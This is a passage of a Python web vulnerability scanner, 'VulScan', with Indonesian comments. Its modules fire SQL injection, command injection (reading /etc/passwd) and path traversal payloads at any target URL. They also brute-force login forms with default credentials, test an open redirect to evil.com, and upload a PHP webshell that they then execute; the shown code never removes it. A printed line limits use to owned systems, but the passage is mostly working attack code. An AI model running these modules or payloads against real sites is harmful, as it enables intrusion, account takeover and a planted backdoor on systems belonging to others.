# ═══════════════════════════════════════════════════════

SQLI_BLIND_PAYLOADS = [
    "' AND SLEEP(4)-- -",
    "' AND SLEEP(4)#",
    "1' AND SLEEP(4)-- -",
    "\" AND SLEEP(4)-- -",
    "' AND (SELECT * FROM (SELECT(SLEEP(4)))a)-- -",
    "'; WAITFOR DELAY '0:0:4'--",
    "1; WAITFOR DELAY '0:0:4'--",
    "' OR SLEEP(4)-- -",
    "1 AND SLEEP(4)-- -",
]

def _measure_baseline_time(url: str, runs: int = 3) -> float:
    """Ukur rata-rata waktu response asli (tanpa payload)."""
    times = []
    for _ in range(runs):
        _, t = get_timed(url)
        if t > 0:
            times.append(t)
    return (sum(times) / len(times)) if times else 1.0

def scan_sqliblind(target_url: str):
    section("SQL Injection Blind — Time-based")
    found_any = False

    baseline_resp = get(target_url)
    if baseline_resp is None:
        result_row(WARN, "Tidak bisa terhubung"); return

    # ── 1. URL params ─────────────────────────────────────────────────────────
    params = urllib.parse.parse_qs(urllib.parse.urlparse(target_url).query)
    if params:
        print(f"  {INFO} Testing {len(params)} URL param(s) — Blind SQLi (ukur baseline dulu)...")
        for param in params:
            # Ukur baseline waktu untuk param ini
            print(f"  {TRY} Mengukur baseline waktu untuk param '{param}'...", end="\r")
            base_url_normal = inject_param(target_url, param, "normalvalue")
            avg_base = _measure_baseline_time(base_url_normal, runs=2)
            # Threshold: 2x baseline + 1.5 detik minimum gap, minimal 3 detik
            threshold = max(avg_base * 2 + 1.5, 3.0)
            print(f"  {INFO} Param '{param}' — baseline avg={avg_base:.2f}s, threshold={threshold:.2f}s")

            vuln_found = False
            for payload in SQLI_BLIND_PAYLOADS:
                print(f"  {TRY} Param='{param}' payload={payload[:35]!r}", end="\r")
                r, elapsed = get_timed(inject_param(target_url, param, payload))
                if elapsed >= threshold:
                    detail = f"Blind SQLi | param='{param}' | delay={elapsed:.2f}s (baseline={avg_base:.2f}s) | payload: {payload}"
                    add_vuln("SQLiBlind", detail)
                    print(f"\n  {VULN} {detail}")
                    found_any = True
                    vuln_found = True
                    break
            if not vuln_found:
                print(f"\r  {SAFE} Param '{param}' — tidak ada delay signifikan (max delay <= threshold)    ")

    # ── 2. Forms ──────────────────────────────────────────────────────────────
    forms = extract_forms(baseline_resp.text, target_url)
    text_forms = [f for f in forms if not any(i["type"] == "password" for i in f["inputs"])]
    if text_forms:
        print(f"  {INFO} Testing {len(text_forms)} form(s) — Blind SQLi...")
        for idx, form in enumerate(text_forms):
            # Ukur baseline waktu form
            norm_data = fill_form_normal(form)
            if form["method"] == "post":
                _, avg_base = post_timed(form["url"], norm_data)
            else:
                qs = urllib.parse.urlencode(norm_data)
                sep = "&" if "?" in form["url"] else "?"
                _, avg_base = get_timed(form["url"] + sep + qs)
            threshold = max(avg_base * 2 + 1.5, 3.0)

            vuln_found = False
            for payload in SQLI_BLIND_PAYLOADS[:5]:
                data = fill_form(form, payload)
                if not data:
                    continue
                if form["method"] == "post":
                    r, elapsed = post_timed(form["url"], data)
                else:
                    qs = urllib.parse.urlencode(data)
                    sep = "&" if "?" in form["url"] else "?"
                    r, elapsed = get_timed(form["url"] + sep + qs)
                if elapsed >= threshold:
                    detail = f"Blind SQLi | form #{idx+1} | delay={elapsed:.2f}s (baseline={avg_base:.2f}s) | payload: {payload}"
                    add_vuln("SQLiBlind", detail)
                    result_row(VULN, detail)
                    found_any = True
                    vuln_found = True
                    break
            if not vuln_found:
                result_row(SAFE, f"Form #{idx+1} — tidak ada delay signifikan")

    if not found_any:
        result_row(SAFE, "Tidak ditemukan Blind SQL Injection")

# ═══════════════════════════════════════════════════════
#  MODUL 4 — COMMAND INJECTION
# ═══════════════════════════════════════════════════════

CMDI_PAYLOADS = [
    "; id",           "| id",           "&& id",
    "`id`",           "$(id)",          "; whoami",
    "| whoami",       "&& whoami",      "; cat /etc/passwd",
    "| cat /etc/passwd", "; ls -la",   "| ls -la",
    "\nid\n",         "%0aid",          "& whoami",
    "& ipconfig",     "| ipconfig",     "& dir",
]

CMDI_DETECT = re.compile(
    r"uid=\d+|root:|www-data|daemon:|bin:|nobody:|"
    r"Windows IP|Volume in drive|Directory of|"
    r"total \d+|drwx|\.bashrc|/home/|/usr/|/var/",
    re.IGNORECASE,
)

def scan_cmdi(target_url: str):
    section("Command Injection")
    found_any = False

    baseline_resp = get(target_url)
    if baseline_resp is None:
        result_row(WARN, "Tidak bisa terhubung"); return
    baseline_text = baseline_resp.text

    # ── URL params ────────────────────────────────────────────────────────────
    params = urllib.parse.parse_qs(urllib.parse.urlparse(target_url).query)
    if params:
        print(f"  {INFO} Testing {len(params)} URL param(s) — Command Injection (dengan baseline)...")
        for param in params:
            param_baseline = get(inject_param(target_url, param, "normal"))
            param_base_text = param_baseline.text if param_baseline else baseline_text

            vuln_found = False
            for payload in CMDI_PAYLOADS:
                r = get(inject_param(target_url, param, payload))
                if r and indicator_new_in_response(CMDI_DETECT, param_base_text, r.text):
                    detail = f"Command Injection | param='{param}' | payload: {payload!r} | output sistem terdeteksi!"
                    add_vuln("CMDi", detail)
                    result_row(VULN, detail)
                    found_any = True
                    vuln_found = True
                    break
            if not vuln_found:
                result_row(SAFE, f"Param '{param}' — tidak ada output command (response sama dengan baseline)")

    # ── Forms ─────────────────────────────────────────────────────────────────
    forms = extract_forms(baseline_text, target_url)
    text_forms = [f for f in forms if not any(i["type"] == "password" for i in f["inputs"])]
    if text_forms:
        print(f"  {INFO} Testing {len(text_forms)} form(s) — Command Injection...")
        for idx, form in enumerate(text_forms):
            norm_data = fill_form_normal(form)
            form_baseline = send_form(form, norm_data)
            form_base_text = form_baseline.text if form_baseline else ""

            vuln_found = False
            for payload in CMDI_PAYLOADS:
                data = fill_form(form, payload)
                if not data:
                    continue
                r = send_form(form, data)
                if r and indicator_new_in_response(CMDI_DETECT, form_base_text, r.text):
                    detail = f"Command Injection | form #{idx+1} ({form['url']}) | payload: {payload!r}"
                    add_vuln("CMDi", detail)
                    result_row(VULN, detail)
                    found_any = True
                    vuln_found = True
                    break
            if not vuln_found:
                result_row(SAFE, f"Form #{idx+1} — tidak ada output command (response sama dengan baseline)")

    if not found_any:
        result_row(SAFE, "Tidak ditemukan Command Injection")

# ═══════════════════════════════════════════════════════
#  MODUL 5 — LOCAL FILE INCLUSION (LFI)
# ═══════════════════════════════════════════════════════

LFI_PAYLOADS = [
    "../../../etc/passwd",
    "../../../../etc/passwd",
    "../../../../../etc/passwd",
    "../../../../../../etc/passwd",
    "../../../etc/passwd%00",
    "..%2F..%2F..%2Fetc%2Fpasswd",
    "....//....//....//etc/passwd",
    "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    "php://filter/convert.base64-encode/resource=index.php",
    "../../../../windows/system32/drivers/etc/hosts",
    "C:\\windows\\system32\\drivers\\etc\\hosts",
]

LFI_DETECT = re.compile(
    r"root:x:0:0|nobody:x:|daemon:x:|/bin/bash|/bin/sh|"
    r"\[fonts\]|localhost\s|127\.0\.0\.1|adm:x:|lp:x:",
    re.IGNORECASE,
)

def scan_lfi(target_url: str):
    section("Local File Inclusion (LFI)")
    found_any = False

    baseline_resp = get(target_url)
    if baseline_resp is None:
        result_row(WARN, "Tidak bisa terhubung"); return
    baseline_text = baseline_resp.text

    params = urllib.parse.parse_qs(urllib.parse.urlparse(target_url).query)
    if not params:
        result_row(INFO, "Tidak ada URL parameter. LFI butuh param seperti ?page=X atau ?file=X")
        return

    print(f"  {INFO} Testing {len(params)} URL param(s) dengan {len(LFI_PAYLOADS)} payload LFI (dengan baseline)...")
    for param in params:
        # Baseline per param
        param_baseline = get(inject_param(target_url, param, "normal"))
        param_base_text = param_baseline.text if param_baseline else baseline_text

        vuln_found = False
        for payload in LFI_PAYLOADS:
            r = get(inject_param(target_url, param, payload))
            if r and indicator_new_in_response(LFI_DETECT, param_base_text, r.text):
                detail = f"LFI | param='{param}' | payload: {payload} | isi file sistem terbaca!"
                add_vuln("LFI", detail)
                result_row(VULN, detail)
                found_any = True
                vuln_found = True
                break
        if not vuln_found:
            result_row(SAFE, f"Param '{param}' — tidak rentan LFI (isi file tidak muncul di response)")

    if not found_any:
        result_row(SAFE, "Tidak ditemukan LFI")

# ═══════════════════════════════════════════════════════
#  MODUL 6 — CSRF DETECTION
# ═══════════════════════════════════════════════════════

CSRF_TOKEN_RE = re.compile(
    r"csrf|token|nonce|_wpnonce|authenticity_token|__requestverificationtoken",
    re.IGNORECASE,
)

def scan_csrf(target_url: str):
    section("CSRF — Cross-Site Request Forgery")
    found_any = False

    resp = get(target_url)
    if resp is None:
        result_row(WARN, "Tidak bisa terhubung"); return

    forms = extract_forms(resp.text, target_url)
    if not forms:
        result_row(INFO, "Tidak ada form ditemukan di halaman ini"); return

    print(f"  {INFO} Memeriksa {len(forms)} form untuk CSRF protection...")
    for i, form in enumerate(forms):
        state_changing = form["method"] == "post"
        has_csrf_token = any(
            CSRF_TOKEN_RE.search(inp["name"]) or CSRF_TOKEN_RE.search(inp.get("value", ""))
            for inp in form["inputs"]
        )
        samesite_ok = any(
            hasattr(c, "get_nonstandard_attr") and
            c.get_nonstandard_attr("SameSite", "").lower() in ("strict", "lax")
            for c in SESSION.cookies
        )
        method_label = f"[{form['method'].upper()}]"

        if state_changing and not has_csrf_token and not samesite_ok:
            detail = f"CSRF | Form #{i+1} {method_label} {form['url']} — tidak ada CSRF token!"
            add_vuln("CSRF", detail)
            result_row(VULN, detail)
            found_any = True
        elif has_csrf_token:
            result_row(SAFE, f"Form #{i+1} {method_label} — CSRF token ditemukan di field hidden")
        else:
            result_row(INFO, f"Form #{i+1} {method_label} — GET form, risiko CSRF rendah")

    if not found_any:
        result_row(SAFE, "Semua form POST memiliki CSRF protection")

# ═══════════════════════════════════════════════════════
#  MODUL 7 — BRUTE FORCE LOGIN
# ═══════════════════════════════════════════════════════

BRUTE_WORDLIST = [
    ("admin",         "admin"),
    ("admin",         "password"),
    ("admin",         "123456"),
    ("admin",         "admin123"),
    ("admin",         "password123"),
    ("admin",         "12345678"),
    ("admin",         "qwerty"),
    ("admin",         "letmein"),
    ("root",          "root"),
    ("root",          "toor"),
    ("root",          "password"),
    ("test",          "test"),
    ("user",          "user"),
    ("user",          "password"),
    ("guest",         "guest"),
    ("admin",         ""),
    ("",              ""),
    ("administrator", "administrator"),
    ("administrator", "password"),
    ("administrator", "admin"),
]

def scan_brute(target_url: str):
    section("Brute Force — Login Form")
    found_any = False

    resp = get(target_url)
    if resp is None:
        result_row(WARN, "Tidak bisa terhubung"); return

    forms = extract_forms(resp.text, target_url)
    login_forms = [f for f in forms if any(i["type"] == "password" for i in f["inputs"])]

    if not login_forms:
        result_row(INFO, "Tidak ada login form (field password) ditemukan"); return

    print(f"  {INFO} Ditemukan {len(login_forms)} login form — mencoba {len(BRUTE_WORDLIST)} kombinasi...")
    for fi, form in enumerate(login_forms):
        ufs = [i for i in form["inputs"] if i["type"] in ("text", "email", "") and i["name"]]
        pfs = [i for i in form["inputs"] if i["type"] == "password" and i["name"]]
        if not ufs or not pfs:
            continue
        uf = ufs[0]["name"]
        pf = pfs[0]["name"]

        for idx, (user, passwd) in enumerate(BRUTE_WORDLIST, 1):
            print(f"  {TRY} [{idx:02d}/{len(BRUTE_WORDLIST)}] {user!r:<20} / {passwd!r}", end="\r")
            data = {}
            for inp in form["inputs"]:
                t, n = inp["type"], inp["name"]
                if t in ("submit", "button", "reset", "image"):
                    continue
                if n == uf:
                    data[n] = user
                elif n == pf:
                    data[n] = passwd
                elif t == "hidden":
                    data[n] = inp["value"] or "1"
                else:
                    data[n] = inp["value"] or "test"
            r = send_form(form, data)
            if r and _is_logged_in(r, form["url"]):
                detail = f"Brute Force BERHASIL | user={user!r} | pass={passwd!r} | redirect ke {r.url}"
                add_vuln("BruteForce", detail)
                print(f"\n  {VULN} {detail}")
                found_any = True
                break
        else:
            print(f"\n  {SAFE} Form #{fi+1} — semua {len(BRUTE_WORDLIST)} kombinasi gagal (tidak ada yang masuk)")

    if not found_any:
        result_row(SAFE, "Tidak ada kredensial yang berhasil")

# ═══════════════════════════════════════════════════════
#  MODUL 8 — OPEN HTTP REDIRECT
# ═══════════════════════════════════════════════════════

REDIRECT_PARAMS = [
    "url", "redirect", "redirect_url", "return", "return_url",
    "next", "next_url", "goto", "dest", "destination", "link",
    "target", "rurl", "r", "u", "forward", "ref",
]
REDIRECT_PAYLOADS = [
    "https://www.tempo.co/",
    "https://evil.com/%0a", 
    "/%0ahttps://tempo.co/",
    "/%0ahttps://tempo.co/",
    "https://tempo.co/%0d%0a",
]

def scan_redirect(target_url: str):
    section("Open HTTP Redirect")
    found_any = False
    base_parsed = urllib.parse.urlparse(target_url)
    base_domain = base_parsed.netloc.lower()

    params = urllib.parse.parse_qs(base_parsed.query)
    redirect_candidates = list({
        p for p in list(params.keys()) + REDIRECT_PARAMS
    })

    print(f"  {INFO} Testing {len(redirect_candidates)} parameter redirect potensial...")
    tested = set()
    for param in redirect_candidates:
        if param in tested:
            continue
        tested.add(param)

        # Baseline: request tanpa payload redirect
        base_r = get(inject_param(target_url, param, "http://normalsite.com"), follow=False)
        base_status = base_r.status_code if base_r else 200
        base_loc    = (base_r.headers.get("Location", "") if base_r else "").lower()

        for payload in REDIRECT_PAYLOADS:
            r = get(inject_param(target_url, param, payload), follow=False)
            if r and r.status_code in (301, 302, 303, 307, 308):
                loc = r.headers.get("Location", "")
                loc_domain = urllib.parse.urlparse(loc).netloc.lower()
                # Pastikan redirect ke evil.com, bukan redirect yang sama dengan baseline
                if "evil.com" in loc_domain and loc.lower() != base_loc:
                    detail = f"Open Redirect | param='{param}' | redirect ke: {loc}"
                    add_vuln("Redirect", detail)
                    result_row(VULN, detail)
                    found_any = True
                    break

    if not found_any:
        result_row(SAFE, "Tidak ditemukan Open HTTP Redirect")

# ═══════════════════════════════════════════════════════
#  MODUL 9 — WEAK SESSION IDs
# ═══════════════════════════════════════════════════════

def scan_session(target_url: str):
    section("Weak Session IDs")
    found_any = False
    sessions_collected = []

    print(f"  {INFO} Mengambil 20 session ID baru (request terpisah)...")
    for _ in range(20):
        s = requests.Session()
        s.headers.update(SESSION.headers)
        try:
            r = s.get(target_url, timeout=TIMEOUT, verify=False)
            for cookie in r.cookies:
                if any(k in cookie.name.lower() for k in
                       ("sess", "session", "sid", "phpsessid", "jsessionid", "asp.net_sessionid")):
                    sessions_collected.append({
                        "name":     cookie.name,
                        "value":    cookie.value,
                        "secure":   cookie.secure,
                        "httponly": bool(cookie.has_nonstandard_attr("HttpOnly")),
                        "samesite": cookie.get_nonstandard_attr("SameSite", "None"),
                    })
        except Exception:
            pass

    if not sessions_collected:
        result_row(INFO, "Tidak ada session cookie ditemukan di halaman ini")
        return

    print(f"  {INFO} Ditemukan {len(sessions_collected)} session cookie — menganalisis...")
    seen: set = set()
    for sc in sessions_collected:
        name, val = sc["name"], sc["value"]
        issues = []
        if len(val) < 16:
            issues.append(f"terlalu pendek ({len(val)} karakter, mudah di-brute force)")
        if val.isdigit():
            issues.append("hanya angka (tidak acak)")
        if re.fullmatch(r"[0-9a-f]+", val.lower()) and len(val) < 24:
            issues.append("hex terlalu pendek (entropi rendah)")
        if not sc["secure"]:
            issues.append("flag Secure tidak ada (cookie bisa dicuri via HTTP)")
        if not sc["httponly"]:
            issues.append("flag HttpOnly tidak ada (rentan XSS cookie theft)")
        if sc["samesite"].lower() in ("none", ""):
            issues.append("SameSite tidak di-set (rentan CSRF)")

        if name not in seen:
            if issues:
                detail = f"Weak Session | {name}={val} | {', '.join(issues)}"
                add_vuln("WeakSession", detail)
                result_row(VULN, detail)
                found_any = True
            else:
                result_row(SAFE, f"Cookie '{name}' — atribut keamanan memadai")
            seen.add(name)

    # Cek sequential
    name0 = sessions_collected[0]["name"]
    vals = [sc["value"] for sc in sessions_collected if sc["name"] == name0]
    if len(vals) >= 3:
        try:
            def to_int(v: str) -> int:
                return int(v, 16) if re.fullmatch(r"[0-9a-f]+", v.lower()) else int(v)
            ints = [to_int(v) for v in vals[:3]]
            diffs = [ints[i+1] - ints[i] for i in range(len(ints)-1)]
            if len(set(diffs)) == 1 and diffs[0] != 0:
                detail = f"Session ID SEQUENTIAL! Selisih tetap={diffs[0]} — sangat mudah diprediksi"
                add_vuln("WeakSession", detail)
                result_row(VULN, detail)
                found_any = True
        except Exception:
            pass

    if not found_any:
        result_row(SAFE, "Session ID terlihat aman")

# ═══════════════════════════════════════════════════════
#  MODUL 10 — CSP BYPASS ANALYSIS
# ═══════════════════════════════════════════════════════

def scan_csp(target_url: str):
    section("CSP — Content Security Policy Analysis")
    found_any = False

    resp = get(target_url)
    if resp is None:
        result_row(WARN, "Tidak bisa terhubung"); return

    csp = resp.headers.get("Content-Security-Policy", "")
    if not csp:
        detail = "Tidak ada header CSP — semua skrip dari semua sumber diizinkan!"
        add_vuln("CSP", detail)
        result_row(VULN, detail)
        found_any = True
    else:
        result_row(INFO, f"CSP ditemukan: {csp[:90]}{'...' if len(csp) > 90 else ''}")
        checks = [
            ("unsafe-inline" in csp,
             "'unsafe-inline' di-set — inline script/style diizinkan"),
            ("unsafe-eval" in csp,
             "'unsafe-eval' di-set — eval() diizinkan"),
            (bool(re.search(r"script-src[^;]*\*", csp)),
             "script-src pakai wildcard '*' — semua domain diizinkan"),
            ("data:" in csp,
             "'data:' URI diizinkan — bisa load skrip via data URI"),
            (not re.search(r"default-src|script-src", csp),
             "Tidak ada default-src / script-src — CSP tidak lengkap"),
            ("http://" in csp,
             "Sumber HTTP (bukan HTTPS) diizinkan — rentan MITM injection"),
            (not re.search(r"frame-ancestors", csp),
            "Tidak ada frame-ancestors — rentan Clickjacking"),
            (not re.search(r"base-uri", csp),
            "Tidak ada base-uri — rentan Base Tag Injection"),
            (not re.search(r"form-action", csp),
            "Tidak ada form-action — form bisa submit ke domain mana saja"),
            (not re.search(r"object-src", csp),
            "Tidak ada object-src — Flash/plugin tidak dibatasi"),
            ("object-src *" in csp or "object-src 'none'" not in csp,
            "object-src tidak di-set 'none' — plugin berbahaya bisa dimuat"),
            (bool(re.search(r"nonce-['\"]?[a-zA-Z0-9+/]{1,8}['\"]?", csp)),
            "Nonce terlalu pendek (< 8 byte) — mudah di-brute force"),
        ]
        for is_vuln, msg in checks:
            if is_vuln:
                add_vuln("CSP", msg)
                result_row(VULN, msg)
                found_any = True
            else:
                result_row(SAFE, f"CSP OK: tidak ada '{msg.split(' ')[0]}'")

    # Security headers tambahan
    extra = {
        "X-Frame-Options":           "anti-Clickjacking",
        "X-Content-Type-Options":    "anti-MIME sniffing",
        "Strict-Transport-Security": "HSTS",
        "Referrer-Policy":           "Referrer leakage protection",
        "Permissions-Policy":        "Feature Policy",
    }
    missing = [f"{h} ({d})" for h, d in extra.items() if h not in resp.headers]
    if missing:
        result_row(WARN, f"Header keamanan tidak ada: {', '.join(missing)}")
    else:
        result_row(SAFE, "Semua security header tambahan hadir")

    if not found_any:
        result_row(SAFE, "CSP terlihat cukup ketat")

# ═══════════════════════════════════════════════════════
#  MODUL 11 — FILE UPLOAD VULNERABILITY
# ═══════════════════════════════════════════════════════

UPLOAD_WEBSHELL_PHP  = b"<?php echo 'VULSCAN_RCE:'.shell_exec($_GET['c']); ?>"
UPLOAD_WEBSHELL_NAME = "403.php"

def scan_upload(target_url: str):
    section("File Upload Vulnerability")
    found_any = False

    resp = get(target_url)
    if resp is None:
        result_row(WARN, "Tidak bisa terhubung"); return

    soup = BeautifulSoup(resp.text, "html.parser")
    upload_forms = []
    for form in soup.find_all("form"):
        if not form.find("input", {"type": "file"}):
            continue
        action = form.get("action", "")
        p = urllib.parse.urlparse(target_url)
        if action.startswith("http"):
            furl = action
        elif action.startswith("/"):
            furl = f"{p.scheme}://{p.netloc}{action}"
        elif action in ("", "#"):
            furl = target_url
        else:
            furl = target_url.rstrip("/") + "/" + action
        upload_forms.append({"url": furl, "form": form})

    if not upload_forms:
        result_row(INFO, "Tidak ada form upload file di halaman ini"); return

    print(f"  {INFO} Ditemukan {len(upload_forms)} form upload — mencoba upload PHP webshell...")
    blocked_re = re.compile(
        r"not allowed|tidak diizinkan|invalid file|file type|only image|"
        r"extension not|rejected|hanya|only|gagal|failed",
        re.IGNORECASE,
    )
    for i, uf in enumerate(upload_forms):
        form_el = uf["form"]
        file_input = form_el.find("input", {"type": "file"})
        file_field = file_input.get("name", "file")

        other_data = {}
        for inp in form_el.find_all("input"):
            t = inp.get("type", "text").lower()
            n = inp.get("name", "")
            if not n or t in ("file", "submit", "button", "reset", "image"):
                continue
            other_data[n] = inp.get("value", "") or ("1" if t == "hidden" else "test")

        try:
            files = {file_field: (UPLOAD_WEBSHELL_NAME, UPLOAD_WEBSHELL_PHP, "application/x-php")}
            r = SESSION.post(uf["url"], files=files, data=other_data,
                             timeout=TIMEOUT, verify=False, allow_redirects=True)
        except Exception as e:
            result_row(WARN, f"Upload error form #{i+1}: {e}"); continue

        if blocked_re.search(r.text):
            result_row(SAFE, f"Form #{i+1} — server menolak file PHP (validasi berjalan)")
            continue

        base = urllib.parse.urlparse(target_url)
        base_root = f"{base.scheme}://{base.netloc}"
        paths = ["/uploads/", "/upload/", "/files/", "/images/", "/media/", "/tmp/"]
        rce_confirmed = False
        for path in paths:
            r2 = get(base_root + path + UPLOAD_WEBSHELL_NAME + "?c=id")
            if r2 and "VULSCAN_RCE:" in r2.text:
                detail = f"File Upload RCE! | form #{i+1} | webshell aktif: {base_root+path+UPLOAD_WEBSHELL_NAME}"
                add_vuln("FileUpload", detail)
                result_row(VULN, detail)
                found_any = True
                rce_confirmed = True
                break
        if not rce_confirmed:
            if r.status_code == 200 and not blocked_re.search(r.text):
                detail = f"File Upload — server tidak menolak PHP | form #{i+1} (path upload tidak diketahui, verifikasi manual)"
                add_vuln("FileUpload", detail)
                result_row(WARN, detail)
                found_any = True

    if not found_any:
        result_row(SAFE, "Tidak ditemukan kerentanan File Upload")

# ═══════════════════════════════════════════════════════
#  LAPORAN AKHIR
# ═══════════════════════════════════════════════════════

def print_final_report(target_url: str, modules_run: list):
    total = sum(len(v) for v in RESULTS.values())
    sep = "═" * 56

    print(f"\n{C}{B}{sep}")
    print(f"  LAPORAN AKHIR — VulScan")
    print(f"{sep}{RS}")
    print(f"  URL    : {target_url}")
    print(f"  Modul  : {', '.join(modules_run)}")
    print(f"  Total  : {R}{B}{total} vulnerability terkonfirmasi{RS}")
    print(f"{C}{sep}{RS}")

    if RESULTS:
        for module, items in RESULTS.items():
            print(f"\n  {R}{B}[{module}] — {len(items)} temuan:{RS}")
            for item in items:
                for line in item.split("\n"):
                    print(f"    {R}-> {line}{RS}")
    else:
        print(f"\n  {G}Tidak ada vulnerability terkonfirmasi.{RS}")
        print(f"  {G}(Semua modul sudah dibandingkan dengan baseline response){RS}")

    print(f"\n  {Y}Prinsip deteksi: setiap temuan dibandingkan vs baseline.{RS}")
    print(f"  {Y}Response sama = tidak dilaporkan. Hanya perbedaan nyata = VULN.{RS}")
    print(f"\n  {Y}Gunakan VulScan HANYA pada sistem yang Anda miliki / izinkan.{RS}")
    print(f"{C}{'═'*56}{RS}\n")

# ═══════════════════════════════════════════════════════
#  MAIN
# ═══════════════════════════════════════════════════════

def main():
    parser = argparse.ArgumentParser(
        prog="vulscan",
        description="VulScan — Web Vulnerability Scanner dengan baseline comparison",
        formatter_class=argparse.RawTextHelpFormatter,
        epilog="""Contoh:
  python vulscan.py -url http://target.com/login.php -all
  python vulscan.py -url http://target.com/page?id=1 -xss -sql -cmdi
  python vulscan.py -url http://target.com/search?q=1 -xss -sqliblind -lfi
        """
    )
    parser.add_argument("-url",       required=True, metavar="URL", help="URL target")
    parser.add_argument("-all",       action="store_true", help="Jalankan semua modul")
    parser.add_argument("-xss",       action="store_true", help="XSS (Reflected + DOM + Stored)")
    parser.add_argument("-sql",       action="store_true", help="SQL Injection + Admin Bypass")
    parser.add_argument("-sqliblind", action="store_true", help="SQL Injection Blind (time-based)")
    parser.add_argument("-cmdi",      action="store_true", help="Command Injection")
    parser.add_argument("-lfi",       action="store_true", help="Local File Inclusion")
    parser.add_argument("-csrf",      action="store_true", help="CSRF Detection")
    parser.add_argument("-brute",     action="store_true", help="Brute Force Login")
    parser.add_argument("-redirect",  action="store_true", help="Open HTTP Redirect")
    parser.add_argument("-session",   action="store_true", help="Weak Session IDs")
    parser.add_argument("-csp",       action="store_true", help="CSP Header Analysis")
    parser.add_argument("-upload",    action="store_true", help="File Upload Vulnerability")

    args = parser.parse_args()

    flags = ["xss", "sql", "sqliblind", "cmdi", "lfi", "csrf",
             "brute", "redirect", "session", "csp", "upload"]
    active = [f for f in flags if getattr(args, f)]
    if not active and not args.all:
        parser.error("Pilih minimal satu modul, atau gunakan -all untuk semua")
    if args.all:
        active = flags

    banner()

    url = args.url.strip()
    if not url.startswith(("http://", "https://")):
        url = "http://" + url
        print(f"  {WARN} Protocol tidak ada, menggunakan: {url}")

    print(f"\n  {B}Target : {url}{RS}")
    print(f"  {B}Modul  : {', '.join(active)}{RS}")
    print(f"  {C}Prinsip: setiap injeksi dibandingkan dengan baseline response{RS}")

    module_map = {
        "xss":       scan_xss,
        "sql":       scan_sqli,
        "sqliblind": scan_sqliblind,
        "cmdi":      scan_cmdi,
        "lfi":       scan_lfi,
        "csrf":      scan_csrf,
        "brute":     scan_brute,
        "redirect":  scan_redirect,
        "session":   scan_session,
        "csp":       scan_csp,
        "upload":    scan_upload,
    }

    for mod in active:
        module_map[mod](url)

    print_final_report(url, active)


if __name__ == "__main__":
    main()
